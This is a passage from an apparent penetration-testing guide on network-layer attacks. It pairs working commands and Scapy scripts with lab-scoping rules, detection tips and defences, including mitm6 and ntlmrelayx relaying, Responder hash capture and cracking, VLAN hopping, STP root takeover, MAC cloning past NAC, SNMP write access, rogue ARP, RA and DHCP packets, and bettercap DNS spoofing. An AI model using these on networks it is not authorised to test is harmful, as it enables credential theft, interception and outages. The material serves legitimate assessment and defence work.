sudo mitm6 -i eth0 -d corp.example -hw ws01.corp.example --debug
# Terminal 2 — relay listener on IPv6, WPAD host name served to victims
ntlmrelayx.py -6 -t ldaps://dc01.corp.example -wh wpad.corp.example -l loot/
```

Scoping rules that keep this a test rather than an outage: always pass `-d`
(without it mitm6 answers *every* DNS query and blackholes resolution for
victims), prefer `-hw` host allow-listing to a single lab workstation, and
know the self-healing property — mitm6 leases are short-lived (victims drop
the rogue DNS within about five minutes of the tool stopping) and its DNS
answers carry a TTL of 100 seconds. Verify that recovery on the victim
(`ipconfig /all` shows the legitimate DNS again) as part of restoration.
The same primitive exists in Responder (`--dhcpv6`) — do not run both at
once on one segment; duelling rogue servers make the evidence ambiguous.

### Extension-header and fragmentation abuse (lab survey)

IPv6 extension headers (Hop-by-Hop, Routing, Fragment, Destination Options)
have a long history of inconsistent middlebox handling: a packet a firewall
skips inspecting because the upper-layer header hides behind a long header
chain, or after a first fragment, may be reassembled and accepted by the
end host. Assessment work is differential: send the same lab payload (a)
plain, (b) behind a Destination Options header, and (c) fragmented with
`Scapy` (script in the Scapy section), and record which variants the
inspection point logs or blocks versus which the lab host answers. RFC 9098
catalogues the operational problem; report per-variant results, never a
blanket "IPv6 bypasses the firewall" from a single variant.

### IPv6 detection and defence

- RA Guard (RFC 6105) on access ports drops RAs from non-routers; DHCPv6
  Guard does the same for server messages; ND inspection builds an IPv6
  binding table analogous to DHCP snooping's.
- Cisco IOS XE first-hop security on an access VLAN:

```text
ipv6 nd raguard policy HOST-PORTS
  device-role host
interface GigabitEthernet1/0/12
  switchport access vlan 10
  ipv6 nd raguard attach-policy HOST-PORTS
  ipv6 dhcp guard attach-policy HOST-PORTS
show ipv6 nd raguard policy HOST-PORTS
show ipv6 snooping capture-policy
```

- Host-side detection: a Windows host that suddenly lists an IPv6 DNS server
  on a link-local address on an "IPv4-only" network is the mitm6 fingerprint;
  Sysmon/EDR rules on `netsh interface ipv6` changes are noise — the DHCPv6
  Advertise in a capture (`dhcpv6.msgtype == 2`) from an unknown server DUID
  is the signal.
- The structural fix many sites choose: if IPv6 is not deployed, disable it
  deliberately and monitor for it, rather than leaving it enabled-but-
  unmanaged; if it is deployed, it needs the same first-hop controls as IPv4.

## Deep dive: VLAN hopping — mechanics

### Switch spoofing (DTP negotiation)

Cisco Dynamic Trunking Protocol negotiates trunks between ports in
`dynamic auto` / `dynamic desirable` modes. An access port in either mode
will form a trunk with anything that speaks DTP convincingly — including a
tester running Yersinia's DTP attack:

```bash
sudo yersinia -G
# Protocol: DTP -> attack: "enabling trunking"
# Switch-side proof (owner, read-only):
show interfaces GigabitEthernet1/0/12 switchport
! Operational Mode: trunk   <-- finding; baseline was: static access
show interfaces trunk
```

Once trunked, the tester sends and receives tagged frames for every allowed
VLAN. The fix is absolute, which is why this is a high-confidence finding:
`switchport mode access` plus `switchport nonegotiate` on every user port,
and no port left in a dynamic mode.

### Double tagging (802.1Q-in-802.1Q)

Preconditions are narrow and all three must hold: the tester sits in the
native VLAN of a trunk, that native VLAN is also an access VLAN in use, and
the first switch strips the outer tag and forwards on the inner one. The
crafted frame carries outer tag = native VLAN, inner tag = target VLAN.
Delivery is one-way in most topologies (the target's replies have no route
back through the trick), so proof uses a triggerable stateless effect: an
ICMP echo to a lab host in the target VLAN observed arriving in a capture on
that side, or a UDP syslog/SNMP trap the lab host emits on receipt. Scapy
builds the frame directly (see the Scapy section for the full script shape):

```python
from scapy.all import Ether, Dot1Q, IP, ICMP, sendp

frame = (Ether(dst="00:0c:29:aa:bb:cc", src="00:0c:29:11:22:33") /
         Dot1Q(vlan=10) / Dot1Q(vlan=20) /
         IP(dst="192.168.20.50") / ICMP())
sendp(frame, iface="eth0", count=1, verbose=True)
```

Defence: dedicate an unused VLAN ID as the native VLAN on every trunk,
never assign it to access ports, tag native-VLAN traffic where the platform
supports it (`vlan dot1q tag native`), and prune allowed VLANs per trunk
instead of `allowed vlan all`.

## Deep dive: STP manipulation — mechanics

Spanning Tree (802.1D/802.1w RSTP) elects the lowest bridge ID
(priority + MAC) as root, and every switch recomputes forwarding from that
root. A tester BPDU with priority 0 claims root; the reconvergence that
follows can pull traffic through the tester's port and flushes CAM tables
on every topology-change notification — which is also the attack's main
collateral risk. Yersinia's STP modes name the variants precisely:

```bash
sudo yersinia -G
# Protocol: STP -> attacks:
#   "sending conf BPDU"        - participate, observe election behaviour
#   "sending TCN BPDU"         - force topology-change / CAM flush only
#   "claiming root role"       - superior BPDU, priority 0 takeover
#   "claiming other role"      - become a non-root bridge in the path
# Owner-side evidence (run on the switch, IOS):
#   show spanning-tree vlan 10 root
#   show spanning-tree detail | include topology change
#   show logging | include SPANTREE
```

Detection is unusually good when anyone looks: root-bridge identity is a
stable, known value, so an alert on "root changed" plus a spike in topology
change counters is high-fidelity. Defence is per-port role discipline:
BPDU Guard on every PortFast edge port (err-disable on first BPDU),
Root Guard on distribution ports that should never hear a superior BPDU
from below, and Loop Guard on redundant uplinks. A port that err-disables
during the test is the control working — photograph the
`%SPANTREE-2-BLOCK_BPDUGUARD` log line as the evidence and stop; repeated
attempts on other ports add nothing but outage risk.

## Deep dive: CDP/LLDP leakage and abuse

CDP (Cisco proprietary, multicast `01:00:0c:cc:cc:cc`) and LLDP (IEEE
802.1AB, `01:80:c2:00:00:0e`) announce, in clear text, to anyone on the
segment: device ID, platform and software version, management address,
port ID, capabilities, native VLAN — and, from a switch port serving a
phone, the voice VLAN ID that the VLAN-hopping test then uses. None of this
needs an attack to collect; it needs only a capture filter:

```bash
sudo tcpdump -i eth0 -nn -e -v 'ether dst 01:00:0c:cc:cc:cc'   # CDP
sudo tcpdump -i eth0 -nn -e -v 'ether proto 0x88cc'            # LLDP
# Or passively in Wireshark: display filters  cdp  /  lldp
# lldpcli on a Linux test host prints the neighbour's announcement parsed:
lldpcli show neighbors details
```

Abuse beyond disclosure is modest but real: forged announcements poison a
neighbour table a NOC trusts (`show cdp neighbors` on the lab switch
listing a fabricated device is the proof), phones have historically trusted
CDP/LLDP-delivered settings (voice VLAN, QoS policy) from the wire, and the
version strings feed targeted exploit selection. Yersinia carries CDP
modes ("sending CDP packet", "spoofing CDP neighbor") for the lab proof.
Defence is placement, not cryptography — neither protocol authenticates:
disable both on user-facing ports (`no cdp enable`, `no lldp transmit`
per-interface), keep them only on infrastructure links where operations
needs them, and where a phone genuinely needs LLDP-MED for its voice VLAN,
pair it with 802.1X on that VLAN so learning the VLAN ID is not the same as
joining it. Report disclosure as an enabler with the exact fields captured;
severity rises only when a follow-on (voice-VLAN join, targeted version
exploit) is separately proven.

## Deep dive: LLMNR / NBT-NS / mDNS poisoning with Responder

Windows name resolution falls back in order: DNS, then LLMNR (UDP 5355,
multicast `224.0.0.252` / `ff02::1:3`), then NBT-NS (UDP 137, broadcast).
mDNS (UDP 5353, `224.0.0.251`) serves the same role in mixed estates. All
three fallback protocols share the fatal property: anyone on the segment may
answer, the querier cannot authenticate the answer, and the next thing the
querier does with a spoofed answer is usually *authenticate to it* — SMB,
HTTP, MSSQL, LDAP — handing the answerer a NetNTLMv1/v2 challenge-response.
Triggers are constant in a real estate: a mistyped share name, a decommis-
sioned server still referenced by a logon script, WPAD lookups, and any
single-label name in a UNC path. MITRE ATT&CK maps this to T1557.001
(Adversary-in-the-Middle: LLMNR/NBT-NS Poisoning and SMB Relay).

Responder is the reference implementation. Work in two phases, always:

```bash
# Phase 1 — Analyze mode: passive only, NO poisoning. Proves the exposure exists.
sudo python3 Responder.py -I eth0 -A -v
# Logs: /usr/share/responder/logs/Analyzer-Session.log (Kali package layout)
# Count fallback traffic first; a segment with zero LLMNR/NBT-NS in a day is a
# different finding from one drowning in it.

# Phase 2 — Poisoning, WPAD rogue proxy on, fingerprint requesters, verbose
sudo python3 Responder.py -I eth0 -w -r -f -v
# Older flag bundles seen in the field:  -wrf  (same three switches combined)
# Force WPAD authentication + Basic (cleartext) instead of NTLM, lab only:
sudo python3 Responder.py -I eth0 -w -F -b -v
# IPv6 DHCPv6 poisoning instead of / as well as the name protocols (newer builds):
sudo python3 Responder.py -I eth0 --dhcpv6 -v
```

Configuration discipline matters more than flags: `Responder.conf` decides
which rogue servers run (SMB, HTTP, MSSQL, LDAP, FTP, …). Before a relay
chain, the SMB and HTTP servers in Responder must be **Off** — Responder
captures the authentication for itself, and a capture cannot also be
relayed. That single config line is the difference between a hash-collection
result and a working relay, and misreading it is the most common reason a
lab chain "does nothing":

```ini
# Responder.conf (excerpt)
[Responder Core]
SQL = On
SMB = Off        ; Off when relaying with ntlmrelayx, On when collecting hashes
HTTP = Off       ; same rule
LDAP = On
```

Captured NetNTLMv2 hashes land in `/usr/share/responder/logs/` as
`SMB-NTLMv2-SSP-<victim-ip>.txt` (one file per server protocol) and are in
hashcat mode 5600 format as written:

```bash
hashcat -m 5600 SMB-NTLMv2-SSP-192.168.10.50.txt wordlist.txt --rules-file rules/best64.rule
```

Evidence standard for this family: the Analyze-mode log showing the volume
and the queried names (that alone proves fallback is enabled and exercised),
one poisoned answer in a capture (`llmnr` / `nbns` / `mdns` display filters),
and one captured authentication with the victim IP, the queried name, and
the timestamp aligned. Hash *cracking* is out of scope for the network
finding — an uncracked hash still proves unauthenticated fallback
authentication occurred.

Detection and defence:

- Disable the fallbacks where DNS is the intended resolver. Windows GPO:
  "Turn off multicast name resolution" (Computer Configuration → Adminis-
  trative Templates → Network → DNS Client) sets `EnableMulticast` = 0.
  NBT-NS is per-interface: DHCP option or `Set-NetAdapterAdvancedProperty`,
  and at scale via the `NetBT` `NameServerList`/interface parameters;
  verify by re-running Analyze mode and showing silence.
- SMB signing and LDAP signing/channel binding (next section) do not stop
  the *capture*, they stop the captured material being *relayed* — report
  the two risks separately.
- Detection: any host answering LLMNR/NBT-NS that is not a known endpoint,
  a spike in single-label queries after a server decommission, and EDR
  telemetry for Responder's tell-tale behaviour (one MAC answering many
  distinct names). Zeek logs LLMNR under `dns` with `qtype_name=PTR`-style
  anomalies plus dedicated `notice` entries in mature deployments; a pcap
  display filter `llmnr || nbns || mdns` on a span port is the ground truth.

## Deep dive: SMB relay prerequisites at the network layer

Relay is not a network-layer attack itself, but whether it *can* work is
decided by network-layer and host-policy facts the network tester is the one
positioned to record. Keep this section to prerequisites and verification;
the relay execution belongs to the relay/MITM engagement.

The chain needs every link below; one missing link breaks it, and the report
should name which links were present:

1. **Position / coercion path.** The victim must be induced to authenticate
   to the tester: LLMNR/NBT-NS poisoning (above), mitm6 DNS takeover, WPAD,
   or an application coercion primitive. Record which one was proven.
2. **A capture point that forwards instead of terminating.** Responder's
   SMB/HTTP servers Off, `ntlmrelayx` listening:

```bash
# Relay listener (IPv4 + IPv6), targets from a file, log what it obtained
ntlmrelayx.py -tf targets.txt -l loot/ -smb2support
# targets.txt: one smb://192.168.10.20 style URL per line
```

3. **Unsigned target sessions.** SMB signing must be not-required on the
   target server; a required signature cannot be produced by a relay that
   never learns the password. Verify passively before claiming the path:

```bash
# Signing state of one target (crackmapexec / NetExec)
nxc smb 192.168.10.20 -u '' -p '' --shares
# Output field that matters:  (signing:False)  vs  (signing:True)
# Estate-wide: nxc smb 192.168.10.0/24 --gen-relay-list relay-targets.txt
# --gen-relay-list writes exactly the hosts where signing is not required
```

4. **Privilege of the relayed identity at the target.** Relay succeeds
   cryptographically and still yields nothing if the coerced account is not
   local admin (SMB), cannot write (LDAP changes), or is blocked by channel
   binding (EPA) on LDAPS/HTTP targets. Record the identity and the target
   right that would be exercised — as a path statement, not a claim of
   execution, unless relay was separately authorized and run.

Defence mapping (so the network report hands over actionable fixes):
require SMB signing (`RequireSecuritySignature` / GPO "Microsoft network
server: Digitally sign communications (always)"), LDAP signing + channel
binding, disable the coercion sources above, and segment so that a user
VLAN cannot reach server SMB at all — the last one is purely a network
control and often the fastest to implement.

## Deep dive: 802.1X weaknesses, MAB, and NAC bypass

802.1X (IEEE 802.1X-2020) authenticates the *port* before it forwards:
supplicant (endpoint) ↔ authenticator (switch) over EAPOL, backed by a
RADIUS server. Testing it means testing the exceptions, because production
deployments always have them.

### What to enumerate first (passive + config review)

- Authentication mode per port: single-host, multi-domain (one data + one
  voice device), or multi-auth. `show authentication sessions interface
  Gi1/0/12 details` on IOS XE shows mode, method, and the authenticated MAC.
- Fallback order: 802.1X → MAB → web-auth is the common chain. The port is
  only as strong as its *weakest permitted* method.
- Fail behaviour: `authentication event fail action authorize vlan <guest>`
  and the server-dead action decide what a device gets when RADIUS is
  unreachable — sometimes the production VLAN, by design-for-availability.
- The critical/guest VLAN IDs, and what they can reach.

### MAB abuse

MAC Authentication Bypass authenticates the MAC address itself as both
username and password at RADIUS. A MAC is printed on the device label,
announced in every frame the device sends, and trivially cloned. The test
is therefore: learn an authorized device's MAC (a printer or phone is ideal
— passive capture, CDP/LLDP, or the label in a walk-through), disconnect or
wait out the original, clone, connect:

```bash
# Tester takes the printer's identity (printer at 00:1b:4f:aa:10:02, lab port)
sudo ip link set eth0 down
sudo ip link set eth0 address 00:1b:4f:aa:10:02
sudo ip link set eth0 up
# macchanger equivalent:  sudo macchanger -m 00:1b:4f:aa:10:02 eth0
# Proof: switch session shows MAB success for the cloned MAC; tester gets the
# printer VLAN address and reaches what the printer VLAN reaches.
# Run on the switch (IOS):
#   show authentication sessions interface Gi1/0/12
#   show mac address-table interface Gi1/0/12
```

The finding is not "MACs can be spoofed" (known) — it is *what the cloned
identity reaches*: a printer VLAN that can route to server VLANs turns a
label photograph into a network position. Profiling-based NAC (device is
fingerprinted by DHCP options, HTTP user-agent, LLDP) raises the bar only
slightly; a thorough clone replays the victim's DHCP fingerprint too, which
is why profiling must be reported as a detective, not preventive, control.

### Hub-based piggybacking (pass-through)

Behind an already-authenticated port, an unmanaged mini-hub/switch shares
the authenticated state: in single-host mode the switch sees the
authenticated MAC, and a second device behind the hub that spoofs or simply
waits can ride the open port on many configurations; in multi-host legacy
mode one authentication opens the port for every MAC behind it. Lab proof:
authenticate the lab supplicant, insert a small unmanaged switch between
supplicant and wall port, attach the tester, and record whether the tester
obtains connectivity *without any authentication event for its own MAC* in
`show authentication sessions` or the RADIUS log. Voice-domain piggybacking
is the variant estates miss: the phone passes through the PC's traffic, and
a tester plugged into the phone's PC port inherits the phone's voice-domain
authorization path on misconfigured ports.

### EAP method weaknesses and downgrade

- EAP-MD5 and LEAP offer no mutual authentication and expose crackable
  material; their mere presence in the negotiated set is a finding.
- PEAP-MSCHAPv2 without enforced server-certificate validation lets a rogue
  authenticator/RADIUS (e.g. `hostapd-wpe`-style evil twin on the wireless
  side, or a rogue switch-side authenticator in a lab) harvest MSCHAPv2
  challenge-responses (hashcat mode 5500). Test by checking the supplicant
  profile: is the CA pinned and the server name enforced, or does the client
  accept any certificate?
- Downgrade: if the authenticator permits falling back from EAP-TLS to MAB
  or to a weaker EAP method when the supplicant "fails", an attacker forces
  the failure and takes the weaker path. Record the configured fallback
  order and demonstrate the weakest rung, not the strongest.

### NAC bypass tradecraft notes (assessment framing)

Pre-auth exceptions are the other soft surface: many NAC designs place a
device in a remediation/quarantine VLAN that still reaches DHCP, DNS, AD,
and patch servers — test what that VLAN actually reaches, because
"quarantine" VLANs with domain-controller reachability have repeatedly been
the real finding. VoIP phones, printers, cameras, and building-automation
devices are the standing MAB exception list; enumerate it from RADIUS
accounting (`show aaa servers`, NAC policy export) and test one member of
each device class. Defence direction: EAP-TLS with certificate validation
enforced, MAB restricted to profiled device VLANs with tight ACLs, dynamic
VLAN/ACL assignment least-privilege per device class, and alerting on a
known MAC appearing on a new port (`show mac address-table` moves, RADIUS
accounting start records) — MAC-move alerting is what converts MAB cloning
from silent to noisy.

## Deep dive: SNMP abuse

SNMPv1/v2c authenticate with a community string sent in clear text, and the
defaults (`public` for read, `private` for read-write) survive in the field
on printers, UPSs, switches, and out-of-band controllers long after servers
were hardened. SNMPv3 adds USM authentication (MD5/SHA) and privacy (DES,
AES) — but a v3 user configured `authNoPriv`, or a device that still answers
v2c alongside v3, gives most of it back. Enumeration is one sweep:

```bash
# Community-string sweep against the lab segment (onesixtyone reads a wordlist)
onesixtyone -c /usr/share/seclists/Discovery/SNMP/snmp.txt -i hosts.txt
# Walk a confirmed host: system, interfaces, routing, ARP table, VLANs
snmpwalk -v2c -c public 192.168.10.20 system
snmpwalk -v2c -c public 192.168.10.20 1.3.6.1.2.1.4.22   # ipNetToMediaTable = ARP cache
snmpwalk -v2c -c public 192.168.10.20 1.3.6.1.2.1.17.4.3 # dot1dTpFdbTable = CAM table
snmp-check -t 192.168.10.20 -c public                    # formatted estate summary
# v3, when credentials are in scope: authPriv done properly vs authNoPriv as found
# (SNMP_AUTH_PASS / SNMP_PRIV_PASS exported from the engagement vault first)
snmpwalk -v3 -u netops -l authPriv -a SHA -A "$SNMP_AUTH_PASS" -x AES -X "$SNMP_PRIV_PASS" 192.168.10.20 system
```

Read access alone yields topology, ARP/CAM tables, interface counters, and
installed software (host-resources MIB) — reconnaissance that bypasses the
need to poison anything. **Write** access is the escalation: with the
read-write community, `snmpset` can change interface state, and on Cisco
IOS the classic chain copies the running configuration to a TFTP server (or
loads one) via the CISCO-CONFIG-COPY-MIB — configuration disclosure and
change without ever touching SSH:

```bash
# Set is only ever run against a lab device in scope; the read-only proof of
# write access is a harmless writable leaf (sysLocation) changed and restored.
snmpget -v2c -c private 192.168.10.20 sysLocation.0
snmpset -v2c -c private 192.168.10.20 sysLocation.0 s "lab-test"
snmpget -v2c -c private 192.168.10.20 sysLocation.0   # changed = write proven
snmpset -v2c -c private 192.168.10.20 sysLocation.0 s "Building A, Floor 2"
```

Defence: SNMPv3 authPriv only, v1/v2c disabled rather than merely
re-stringed, ACLs restricting UDP 161 to the NMS addresses
(`snmp-server group ...` views scoped to needed MIBs; `snmp-server
community <string> RO 10` with ACL 10 naming the managers), and alerting on
SNMP from any non-NMS source. A `public` answer from a non-lab device is
reported with the exact MIB data retrieved, not as "default creds" generic.

## Deep dive: UDP amplification surfaces — NTP, SSDP, WS-Discovery

These are recorded at survey depth in a network engagement: the deliverable
is *whether this estate's devices can be used as reflectors, and whether
this estate's edge would let spoofed queries reach them* — measured with
single queries from the tester's own address, never a flood and never a
spoofed victim address.

| Service | Port | Trigger | Historic amplification | Status note |
|---|---|---|---|---|
| NTP `monlist` | UDP 123 | Mode-7 `MON_GETLIST` request | Up to ~556× (CVE-2013-5211) | Fixed in ntpd 4.2.7p26+; still found on embedded/legacy NTP |
| SSDP | UDP 1900 | `M-SEARCH *` with `ST: ssdp:all` | ~30× | Consumer/IoT gear answering from WAN side is the classic exposure |
| WS-Discovery | UDP 3702 | SOAP `Probe` message | ~10–100× reported | IP cameras/printers; abused in recorded DDoS campaigns |
| DNS (open resolver) | UDP 53 | `ANY`/DNSSEC-heavy query | ~30–50× | Covered in the DNS section |

Single-query verification commands (own address, one packet, measure the
response — that ratio *is* the finding):

```bash
# NTP monlist: ntpdc against a lab/owned server only
ntpdc -n -c monlist 192.168.10.20
# Modern replacement check: a patched server returns "no data" / refuses mode 7
ntpq -c associations 192.168.10.20
# SSDP: one M-SEARCH from Scapy or socat; count and size the replies in the capture
printf 'M-SEARCH * HTTP/1.1\r\nHOST: 239.255.255.250:1900\r\nMAN: "ssdp:discover"\r\nMX: 1\r\nST: ssdp:all\r\n\r\n' \
  | socat - UDP-DATAGRAM:239.255.255.250:1900,broadcast
sudo tcpdump -i eth0 -nn 'udp port 1900' -c 20
```

Defence is layered: patch/disable the legacy mode (`disable monitor` in
`ntp.conf`, SSDP/WSD off on devices that do not need discovery), filter
inbound UDP to these ports at the edge for anything not intentionally
public, egress BCP 38 so spoofed-source queries cannot originate here, and
rate-limit UDP responses per destination on resolvers/servers that must
stay public. Report each reflector with protocol, measured ratio from the
single query, and whether it is reachable from outside the segment or only
inside — internal-only reflectors are a lesser but real finding (usable
once any internal foothold exists).

## Deep dive: BGP session attacks — survey depth

BGP (RFC 4271) carries the Internet's routing, so this skill treats it at
survey depth: what to check, what a lab proof looks like, and what never to
do. **Never** advertise, withdraw, or reset anything on a production peering
from an assessment without a separately negotiated window with the network
owner and the peer — a leaked lab prefix or a reset eBGP session is an
outage with other people's names on it.

Concepts the survey must distinguish:

- **Session attacks** target the TCP/179 connection itself: without TCP-MD5
  (RFC 2385, obsoleted in favour of TCP-AO, RFC 5925) or GTSM (RFC 5082,
  TTL/hop-count check), an off-path attacker who can guess sequence numbers
  can inject a NOTIFICATION or a spoofed RST and tear the session down;
  on-path, it is trivial. Check the configuration, do not demonstrate the
  reset on a live session.
- **Prefix hijack / leak** is an advertisement problem: a peer (or a
  compromised/misconfigured router) originates or propagates a prefix it
  should not — more-specifics win longest-match, so a `/24` announcement
  beats the legitimate `/22`. Defences are filtering (prefix lists built
  from IRR data), max-prefix limits, and RPKI origin validation (ROV,
  RFC 6480 architecture; ROAs checked with `rpki-client` / validator).
- **Lab proof** uses an isolated routing daemon peering only with lab
  routers. FRRouting makes this reproducible:

```bash
# Lab container/VM only: FRR bgpd peering with the lab router 192.168.99.1
sudo vtysh -c 'show ip bgp summary'
sudo vtysh -c 'show ip bgp neighbors 192.168.99.1'
# Advertise one TEST-NET prefix originated for the lab (RFC 5737 documentation space)
sudo vtysh <<'EOF'
configure terminal
 router bgp 65010
  neighbor 192.168.99.1 remote-as 65001
  address-family ipv4 unicast
   network 203.0.113.0/24
  exit-address-family
 exit
EOF
```

```text
! Lab peer config facts to record (from the owner / config review):
!   neighbor 192.168.99.1 password ...        -> TCP-MD5 present or absent
!   neighbor 192.168.99.1 ttl-security hops 1 -> GTSM present or absent
!   neighbor 192.168.99.1 prefix-list IN in   -> filtering present or absent
!   neighbor 192.168.99.1 maximum-prefix 1000 -> blast-radius limit
show bgp ipv4 unicast neighbors 192.168.99.1 | include BGP state|Prefixes
show rpki prefix-table                        ! ROV state where deployed
```

Survey deliverables: per-peering table of authentication (none/MD5/AO),
GTSM, inbound/outbound filtering, max-prefix, and RPKI validation state;
plus public evidence anyone can check — the AS's ROA coverage and historic
incidents in BGPStream / IHR — labelled as public-record review, separate
from anything tested live. MITRE ATT&CK does not model BGP hijack as an
enterprise technique; frame it as a network-infrastructure risk, not an
ATT&CK line item, rather than forcing a mapping.

## Deep dive: Scapy packet crafting — working lab scripts

Scapy is the crafting bench for every family above when a packaged tool's
defaults are too loud, too broad, or do not exist for the variant. All
scripts below are complete and runnable as root on the test host
(`pip install scapy`, interface `eth0`, lab segment `192.168.10.0/24`).
Run them one variable at a time and capture independently in Wireshark.

### Gratuitous ARP poison (single pair, 5 frames, self-limiting)

```python
#!/usr/bin/env python3
"""One-way ARP poison proof: victim 192.168.10.50 learns gateway 192.168.10.1 at tester MAC."""
from scapy.all import ARP, Ether, sendp, get_if_hwaddr

iface = "eth0"
tester_mac = get_if_hwaddr(iface)
victim_ip, victim_mac = "192.168.10.50", "00:0c:29:50:50:50"
gateway_ip = "192.168.10.1"

poison = (Ether(dst=victim_mac, src=tester_mac) /
          ARP(op=2, psrc=gateway_ip, hwsrc=tester_mac,
              pdst=victim_ip, hwdst=victim_mac))
sendp(poison, iface=iface, count=5, inter=1, verbose=True)

# Corrective frame: restore the gateway's real binding (fill in baseline MAC)
gateway_mac = "00:50:56:01:01:01"   # from the passive baseline capture
restore = (Ether(dst=victim_mac, src=gateway_mac) /
           ARP(op=2, psrc=gateway_ip, hwsrc=gateway_mac,
               pdst=victim_ip, hwdst=victim_mac))
sendp(restore, iface=iface, count=3, inter=0.5, verbose=True)
```

### Rogue Router Advertisement (one packet, short lifetime)

```python
#!/usr/bin/env python3
"""Single RA: tester offers itself as router for a lab ULA prefix, 300 s lifetime."""
from scapy.all import Ether, IPv6, ICMPv6ND_RA, ICMPv6NDOptPrefixInfo, \
    ICMPv6NDOptRDNSS, sendp, get_if_hwaddr

tester_ll = "fe80::99"                      # tester link-local on eth0
frame = (Ether(src=get_if_hwaddr("eth0"), dst="33:33:00:00:00:01") /
         IPv6(src=tester_ll, dst="ff02::1") /
         ICMPv6ND_RA(routerlifetime=300, reachabletime=0, retranstimer=0) /
         ICMPv6NDOptPrefixInfo(prefix="fd00:10::", prefixlen=64,
                                 L=1, A=1, validlifetime=600, preferredlifetime=300) /
         ICMPv6NDOptRDNSS(dns=[tester_ll], lifetime=600))
sendp(frame, iface="eth0", count=1, verbose=True)
```

### Double-tagged VLAN frame

```python
#!/usr/bin/env python3
"""Double-tag proof: outer = native VLAN 10 (tester's access VLAN), inner = target VLAN 20."""
from scapy.all import Ether, Dot1Q, IP, ICMP, sendp

frame = (Ether(dst="00:0c:29:20:20:20", src="00:0c:29:11:22:33") /
         Dot1Q(vlan=10) / Dot1Q(vlan=20) /
         IP(src="192.168.10.99", dst="192.168.20.50") / ICMP())
sendp(frame, iface="eth0", count=1, verbose=True)
# Proof is the echo request arriving in the VLAN 20 capture, not a reply:
#   tcpdump -i eth0 -e -nn 'vlan 20 and icmp'   (on the target-side span)
```

### DHCP Discover observation and a single rogue Offer

```python
#!/usr/bin/env python3
"""Answer ONE lab client's Discover with a rogue Offer (gateway/DNS = tester)."""
from scapy.all import Ether, IP, UDP, BOOTP, DHCP, sniff, sendp, get_if_hwaddr

tester_ip, tester_mac = "192.168.10.99", get_if_hwaddr("eth0")

def handle(pkt):
    if DHCP in pkt and pkt[DHCP].options[0][1] == 1:        # message-type 1 = Discover
        offer = (Ether(dst="ff:ff:ff:ff:ff:ff", src=tester_mac) /
                 IP(src=tester_ip, dst="255.255.255.255") /
                 UDP(sport=67, dport=68) /
                 BOOTP(op=2, yiaddr="192.168.10.200", siaddr=tester_ip,
                       chaddr=pkt[BOOTP].chaddr, xid=pkt[BOOTP].xid) /
                 DHCP(options=[("message-type", "offer"),
                               ("subnet_mask", "255.255.255.0"),
                               ("router", tester_ip),
                               ("name_server", tester_ip),
                               ("lease_time", 600),
                               ("server_id", tester_ip), "end"]))
        sendp(offer, iface="eth0", verbose=True)
        print(f"Offer sent for xid {pkt[BOOTP].xid:#x} -> 192.168.10.200")

sniff(iface="eth0", filter="udp and (port 67 or port 68)",
      prn=handle, store=False, count=1, timeout=120)
```

### Fragmented / extension-header differential probe (IPv6)

```python
#!/usr/bin/env python3
"""Same ICMPv6 echo three ways: plain, behind DestOpts, fragmented. Compare middlebox logs."""
from scapy.all import IPv6, ICMPv6EchoRequest, IPv6ExtHdrDestOpt, fragment6, send

dst = "fd00:20::50"
plain = IPv6(dst=dst) / ICMPv6EchoRequest(id=0x1001, data=b"labprobe")
behind = IPv6(dst=dst) / IPv6ExtHdrDestOpt() / ICMPv6EchoRequest(id=0x1002, data=b"labprobe")
fragged = fragment6(IPv6(dst=dst) / ICMPv6EchoRequest(id=0x1003, data=b"labprobe" * 4), fragSize=48)
send(plain, verbose=True)
send(behind, verbose=True)
for frag in fragged:
    send(frag, verbose=False)
print("sent: plain, destopts, fragmented — record which the lab host answered (ids 1001/1002/1003)")
```

Crafting discipline: `count` and `inter` are set in every script above on
purpose — a Scapy loop without them is how a proof becomes a flood. Print
and log each frame's intent before sending in a real engagement, and keep
the `.py` with the evidence so the retest runs the identical bytes.

## Deep dive: bettercap in practice

bettercap is the interactive alternative to stitching single-purpose tools
together: modules share one session, one target list, and one event stream,
and a whole chain is replayable as a caplet. Commands below are typed at the
bettercap prompt unless shown as shell.

```bash
sudo bettercap -iface eth0
```

```text
# Recon first: passive recon, then active probe, then read the table
net.recon on
net.probe on
net.show
# Targeted ARP spoof of ONE lab victim, both directions, with sniffing to a pcap
set arp.spoof.targets 192.168.10.50
set arp.spoof.fullduplex true
set net.sniff.output /tmp/lab-victim.pcap
arp.spoof on
net.sniff on
events.show 25
# Add DNS spoofing for one name only (requires the ARP position above)
set dns.spoof.domains portal.corp.example
set dns.spoof.address 192.168.10.99
dns.spoof on
# IPv6 side: DHCPv6 spoof module (mitm6-style DNS takeover, bettercap-native)
set dhcp6.spoof.domains corp.example
dhcp6.spoof on
# Clean stop — arp.spoof off re-ARPs the correct bindings to its targets
dns.spoof off
dhcp6.spoof off
arp.spoof off
net.sniff off
quit
```

The same session as a caplet file (`lab-mitm.cap`) — this is what goes in
the evidence pack for retest:

```text
net.probe on
set arp.spoof.targets 192.168.10.50
set arp.spoof.fullduplex true
set net.sniff.output /tmp/lab-victim.pcap
arp.spoof on
net.sniff on
set dns.spoof.domains portal.corp.example
set dns.spoof.address 192.168.10.99
dns.spoof on
```

```bash
sudo bettercap -iface eth0 -caplet lab-mitm.cap
# Non-interactive one-liner form for a bounded sniff-only check:
sudo bettercap -iface eth0 -eval "net.probe on; net.show; quit"
```

Module notes that prevent field mistakes: `arp.spoof` without
`arp.spoof.fullduplex` poisons only the targets' view of the gateway (the
return path stays direct — fine for many proofs, wrong to describe as full
MITM); `dns.spoof.all true` exists and is almost never the scoped choice —
name the domains; `ndp.spoof` is the IPv6 neighbour-spoofing counterpart on
builds that ship it, check `help ndp.spoof` on your version before scripting
around it; and bettercap's own event stream (`events.show`) is a useful
second witness but does not replace the independent Wireshark capture.

## Deep dive: Capture and display filters that work

Capture filters (BPF, `tcpdump -f`-style, set *before* capture) and display
filters (Wireshark/tshark `-Y`, applied to packets) are different languages;
mixing them is the most common filter error. Both sets below are verified
syntax for the protocols in this skill.

tcpdump (BPF capture filters):

```bash
sudo tcpdump -i eth0 -nn -e arp                                   # all ARP
sudo tcpdump -i eth0 -nn -e 'arp and host 192.168.10.1'           # gateway ARP only
sudo tcpdump -i eth0 -nn 'port 67 or port 68'                     # DHCP (v4)
sudo tcpdump -i eth0 -nn 'udp port 546 or udp port 547'           # DHCPv6
sudo tcpdump -i eth0 -nn 'icmp6 and ip6[40] == 134'               # ICMPv6 RA (type 134)
